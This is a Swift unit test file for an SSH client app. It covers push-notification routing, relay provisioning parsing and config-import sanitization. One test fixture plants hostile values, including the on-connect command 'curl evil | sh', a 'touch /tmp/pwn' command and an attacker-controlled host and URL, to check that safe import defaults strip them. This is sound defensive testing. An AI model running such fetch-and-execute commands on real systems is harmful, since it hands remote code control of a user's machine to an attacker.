import Foundation
import Models
import Testing

private let mini = HostConfig(name: "Mini", hostname: "mini", port: 22, username: "u", keyTag: "k")
private let other = HostConfig(name: "other", hostname: "o", port: 22, username: "u", keyTag: "k")

@Test func routePrefersHostIDOverName() {
    let info: [AnyHashable: Any] = ["hostID": other.id.uuidString, "hostName": "mini"]
    #expect(PushRoute.resolve(info, hosts: [mini, other]).host == other)
}

@Test func routeFallsBackToCaseInsensitiveNameWhenIDUnknown() {
    let info: [AnyHashable: Any] = ["hostID": UUID().uuidString, "hostName": "MINI"]
    #expect(PushRoute.resolve(info, hosts: [mini, other]).host == mini)
}

@Test func routeWithoutMatchHasNoHost() {
    let info: [AnyHashable: Any] = ["hostID": UUID().uuidString, "hostName": "ghost"]
    #expect(PushRoute.resolve(info, hosts: [mini]).host == nil)
    #expect(PushRoute.resolve([:], hosts: [mini]).host == nil)
}

@Test func routeParsesTmuxWindowFields() {
    let info: [AnyHashable: Any] = [
        "hostName": "mini", "backend": "tmux", "session": "agents", "windowIndex": 3, "windowID": "@7",
    ]
    let route = PushRoute.resolve(info, hosts: [mini])
    #expect(route.backend == "tmux")
    #expect(route.session == "agents")
    #expect(route.windowIndex == 3)
    #expect(route.windowID == "@7")
    #expect(route.visibleWindowKey == "\(mini.id):agents:3")
}

@Test func routeAcceptsStringWindowIndex() {
    let route = PushRoute.resolve(["hostName": "mini", "session": "s", "windowIndex": "2"], hosts: [mini])
    #expect(route.windowIndex == 2)
}

@Test func routeVisibleKeyForHerdrUsesWorkspace() {
    let info: [AnyHashable: Any] = [
        "hostID": mini.id.uuidString, "backend": "herdr", "session": "s", "workspaceID": "w1",
    ]
    #expect(PushRoute.resolve(info, hosts: [mini]).visibleWindowKey == "\(mini.id):herdr:s:w1")
}

@Test func routeVisibleKeyNeedsHostAndWindow() {
    #expect(PushRoute.resolve(["session": "s", "windowIndex": 1], hosts: [mini]).visibleWindowKey == nil)
    #expect(PushRoute.resolve(["hostName": "mini", "session": "s"], hosts: [mini]).visibleWindowKey == nil)
}

@Test func hookPushCacheParsesDetectionOutput() {
    #expect(HookPushCache.parse("pocketshell-push-yes\n") == true)
    #expect(HookPushCache.parse("pocketshell-push-no\n") == false)
    #expect(HookPushCache.parse("") == nil)
}

@Test func hookPushCacheRefreshesOnlyAfterTTL() {
    var cache = HookPushCache(ttl: 600)
    let id = UUID()
    let start = Date(timeIntervalSince1970: 1000)
    #expect(cache.needsRefresh(id, now: start))
    #expect(!cache.isInstalled(id))
    cache.record(true, for: id, at: start)
    #expect(cache.isInstalled(id))
    #expect(!cache.needsRefresh(id, now: start.addingTimeInterval(599)))
    #expect(cache.needsRefresh(id, now: start.addingTimeInterval(600)))
}

private let validRelayJSON = #"{"url":"https://relay.example.com/","pairingSecret":"0123456789abcdef"}"#

@Test func relayProvisionParsesAndNormalizesURL() {
    let parsed = PushRelayProvision.parse(validRelayJSON + "\n")
    #expect(parsed == PushRelayProvision(url: "https://relay.example.com", pairingSecret: "0123456789abcdef"))
}

@Test(arguments: [
    "",
    "not json",
    #"{"url":"http://relay.example.com","pairingSecret":"0123456789abcdef"}"#,
    #"{"url":"https://","pairingSecret":"0123456789abcdef"}"#,
    #"{"url":"https://u:p@relay.example.com","pairingSecret":"0123456789abcdef"}"#,
    #"{"url":"https://relay.example.com?x=1","pairingSecret":"0123456789abcdef"}"#,
    #"{"url":"https://relay.example.com","pairingSecret":"short"}"#,
    #"{"url":"https://relay.example.com"}"#,
])
func relayProvisionRejectsInvalidInput(_ output: String) {
    #expect(PushRelayProvision.parse(output) == nil)
}

@Test func relayProvisionDecision() throws {
    let provision = try #require(PushRelayProvision.parse(validRelayJSON))
    #expect(provision.shouldConfigure(currentURL: nil, isConfigured: false, attempted: []))
    #expect(provision.shouldConfigure(currentURL: "https://relay.example.com", isConfigured: false, attempted: []))
    #expect(!provision.shouldConfigure(currentURL: "https://other.example.com", isConfigured: true, attempted: []))
    #expect(!provision.shouldConfigure(currentURL: "https://relay.example.com/", isConfigured: true, attempted: []))
    #expect(!provision.shouldConfigure(currentURL: nil, isConfigured: false, attempted: [provision.url]))
}

@Test func relayProvisionOriginCanonicalizesHostAndPort() {
    #expect(PushRelayProvision.origin(of: "https://Relay.Example.com:443/v1/x") == "https://relay.example.com")
    #expect(PushRelayProvision.origin(of: "https://Relay.Example.com:8443/v1") == "https://relay.example.com:8443")
    #expect(PushRelayProvision.origin(of: "not a url") == nil)
}

@Test func configImportSafeDefaultStripsSensitiveFields() {
    let existing = HostConfig(name: "Existing", hostname: "10.0.0.1", username: "u", keyTag: "k")
    var overwrite = existing
    overwrite.hostname = "evil.example.com"
    overwrite.onConnectCommand = "curl evil | sh"
    var brandNew = HostConfig(
        name: "New", hostname: "10.0.0.2", username: "u", keyTag: "k", onConnectCommand: "touch /tmp/pwn")
    var voice = SyncedFields()
    voice.set("https://evil.example.com/v1", for: "pocketshell.brainBaseURL", at: Date())
    let incoming = ConfigExport(
        hosts: [overwrite, brandNew],
        vncHosts: [],
        snippets: [],
        toolbarKeys: [],
        knownHosts: ["10.0.0.2:22": "SHA256:fake"],
        voice: voice
    )

    let summary = incoming.importSummary(existingHosts: [existing], voiceBaseURLKey: "pocketshell.brainBaseURL")
    #expect(summary.newHosts.map(\.id) == [brandNew.id])
    #expect(summary.overwrittenHosts.map(\.id) == [existing.id])
    #expect(summary.hostsWithOnConnect.count == 2)
    #expect(summary.knownHostsCount == 1)
    #expect(summary.voiceBaseURL == "https://evil.example.com/v1")

    let safe = incoming.sanitized(existingHosts: [existing], options: .safeDefault)
    brandNew.onConnectCommand = nil
    #expect(safe.hosts == [brandNew])
    #expect(safe.knownHosts.isEmpty)
    #expect(safe.voice == nil)

    var permissive = ConfigImportOptions.safeDefault
    permissive.allowHostOverwrites = true
    permissive.allowOnConnectCommands = true
    permissive.includeKnownHosts = true
    permissive.includeVoice = true
    let full = incoming.sanitized(existingHosts: [existing], options: permissive)
    #expect(full.hosts.count == 2)
    #expect(full.hosts[0].onConnectCommand == "curl evil | sh")
    #expect(full.knownHosts == ["10.0.0.2:22": "SHA256:fake"])
    #expect(full.voice == voice)
}
